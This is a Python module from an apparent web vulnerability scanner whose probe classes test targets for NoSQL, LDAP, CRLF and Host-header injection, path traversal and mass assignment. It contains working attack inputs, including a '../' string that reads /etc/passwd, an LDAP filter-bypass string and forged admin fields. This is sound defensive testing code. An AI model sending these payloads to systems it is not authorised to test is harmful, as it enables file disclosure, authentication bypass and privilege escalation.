"""Extra injection/misc hunters filling Omnitrix's coverage gaps.

NoSQL injection, path traversal / LFI, LDAP injection, CRLF / response-header
injection, Host-header injection (password-reset poisoning), and server-side
mass assignment. Standalone (not in the 22-class registry); bound in
hunters.extra_bindings. Same gate -> probe -> evaluate -> CANDIDATE contract;
benign detection payloads only, within the proof ceiling.
"""
from __future__ import annotations

import re
from typing import Optional
from urllib.parse import urlparse, parse_qsl, urlencode, urlunparse

from schemas.engagement import Severity
from engines.evidence import HTTPRequest, HTTPResponse
from hunters.base import Hunter

MARKER = "0mn1tr1xINJ"


def _append_first_param(url: str, suffix_key: str, value: str) -> str:
    parts = urlparse(url)
    q = parse_qsl(parts.query)
    if q:
        k, _ = q[0]
        q[0] = (k + suffix_key, value)
    else:
        q = [("id" + suffix_key, value)]
    return urlunparse(parts._replace(query=urlencode(q)))


class NoSQLiHunter(Hunter):
    """MongoDB-style operator injection. The tell (seen in the wild): an array /
    operator param makes the backend throw a 500 or a Mongo error."""
    slug = "nosqli"
    cwe = "CWE-943"
    default_severity = Severity.HIGH
    _ERR = re.compile(r"(?i)(MongoError|CastError|BSONError|E11000|"
                      r"\$ne|\$gt|unexpected token .\$|Cannot read propert)")

    def build_probe(self, target: str) -> HTTPRequest:
        return HTTPRequest("GET", _append_first_param(target, "[$ne]", ""),
                           {"User-Agent": "omnitrix-nosqli/1.0"})

    def evaluate(self, request, response) -> Optional[dict]:
        body = response.body or ""
        if self._ERR.search(body) or (response.status_code == 500 and not body.strip()):
            return {"hit": True, "severity": Severity.HIGH,
                    "title": "NoSQL injection: operator param triggers a backend error",
                    "detail": "An operator/array param ([$ne]) caused a Mongo error or "
                              "a 500 — type-confusion. Confirm an auth-bypass with "
                              '{"$ne":null}; never dump the collection.'}
        return {"hit": False}


class PathTraversalHunter(Hunter):
    """LFI / path traversal: read /etc/passwd via ../ sequences."""
    slug = "lfi"
    cwe = "CWE-22"
    default_severity = Severity.HIGH
    PAYLOAD = "../../../../../../../../etc/passwd"
    _PASSWD = re.compile(r"root:.*?:0:0:")
    _WIN = re.compile(r"(?i)\[extensions\]|\[fonts\]")

    def build_probe(self, target: str) -> HTTPRequest:
        return HTTPRequest("GET", _append_first_param(target, "", self.PAYLOAD),
                           {"User-Agent": "omnitrix-lfi/1.0"})

    def evaluate(self, request, response) -> Optional[dict]:
        body = response.body or ""
        if self._PASSWD.search(body) or self._WIN.search(body):
            return {"hit": True, "severity": Severity.CRITICAL,
                    "title": "Path traversal / LFI: local file read confirmed",
                    "detail": "A ../ sequence returned a system file (/etc/passwd or "
                              "win.ini). Read ONE file to prove it; never exfiltrate."}
        return {"hit": False}


class LDAPInjectionHunter(Hunter):
    slug = "ldap"
    cwe = "CWE-90"
    default_severity = Severity.HIGH
    PAYLOAD = "*)(uid=*))(|(uid=*"
    _ERR = re.compile(r"(?i)(javax\.naming|LDAPException|com\.sun\.jndi|"
                      r"invalid DN|Bad search filter)")

    def build_probe(self, target: str) -> HTTPRequest:
        return HTTPRequest("GET", _append_first_param(target, "", self.PAYLOAD),
                           {"User-Agent": "omnitrix-ldap/1.0"})

    def evaluate(self, request, response) -> Optional[dict]:
        m = self._ERR.search(response.body or "")
        if m:
            return {"hit": True, "severity": Severity.HIGH,
                    "title": "LDAP injection: filter metacharacters reach the directory",
                    "detail": f"LDAP error surfaced ('{m.group(0)[:30]}'). Confirm an "
                              f"auth/filter bypass; never enumerate the directory."}
        return {"hit": False}


class CRLFHunter(Hunter):
    """CRLF / response-header injection: smuggle a header via %0d%0a."""
    slug = "crlf"
    cwe = "CWE-113"
    default_severity = Severity.MEDIUM
    INJECTED = f"X-{MARKER}"

    def build_probe(self, target: str) -> HTTPRequest:
        payload = f"1%0d%0a{self.INJECTED}: 1"
        return HTTPRequest("GET", _append_first_param(target, "", payload),
                           {"User-Agent": "omnitrix-crlf/1.0"})

    def evaluate(self, request, response) -> Optional[dict]:
        if any(self.INJECTED.lower() == k.lower() for k in response.headers):
            return {"hit": True, "severity": Severity.MEDIUM,
                    "title": "CRLF injection: attacker header reflected in the response",
                    "detail": f"A CRLF-injected header ('{self.INJECTED}') appeared in "
                              f"the response headers — response splitting / header "
                              f"injection. Prove one header; no cache poisoning of others."}
        return {"hit": False}


class HostHeaderHunter(Hunter):
    """Host-header injection -> password-reset poisoning: the spoofed Host is
    reflected into absolute links the app builds."""
    slug = "host-header"
    cwe = "CWE-644"
    default_severity = Severity.MEDIUM
    EVIL_HOST = f"{MARKER}.omnitrix-poc.example"

    def build_probe(self, target: str) -> HTTPRequest:
        return HTTPRequest("GET", target,
                           {"Host": self.EVIL_HOST, "User-Agent": "omnitrix-host/1.0"})

    def evaluate(self, request, response) -> Optional[dict]:
        if self.EVIL_HOST in (response.body or "") or \
                any(self.EVIL_HOST in v for v in response.headers.values()):
            return {"hit": True, "severity": Severity.MEDIUM,
                    "title": "Host-header injection: spoofed Host reflected in links",
                    "detail": "The app reflected an attacker Host into its output "
                              "(absolute URL / header). On the reset flow this poisons "
                              "the reset link. Confirm on the reset endpoint only."}
        return {"hit": False}


class MassAssignmentHunter(Hunter):
    """Server-side mass assignment: POST privileged fields and see them reflected
    as accepted (role/is_admin). Benign — detection only."""
    slug = "mass-assign"
    cwe = "CWE-915"
    default_severity = Severity.HIGH
    PRIV_FIELDS = {"role": "admin", "is_admin": "true", "isAdmin": "true",
                   "admin": "true", "is_staff": "true"}

    def build_probe(self, target: str) -> HTTPRequest:
        data = {"name": MARKER, **self.PRIV_FIELDS}
        return HTTPRequest("POST", target,
                           {"Content-Type": "application/x-www-form-urlencoded",
                            "User-Agent": "omnitrix-massassign/1.0"},
                           body=urlencode(data))

    def evaluate(self, request, response) -> Optional[dict]:
        body = (response.body or "").lower()
        if 200 <= response.status_code < 300 and (
                '"role":"admin"' in body or '"is_admin":true' in body
                or '"isadmin":true' in body or '"admin":true' in body):
            return {"hit": True, "severity": Severity.HIGH,
                    "title": "Mass assignment: privileged field accepted",
                    "detail": "A privileged field (role/is_admin) submitted in the body "
                              "was reflected as set on the object. Confirm the privilege "
                              "actually takes effect; don't abuse it."}
        return {"hit": False}
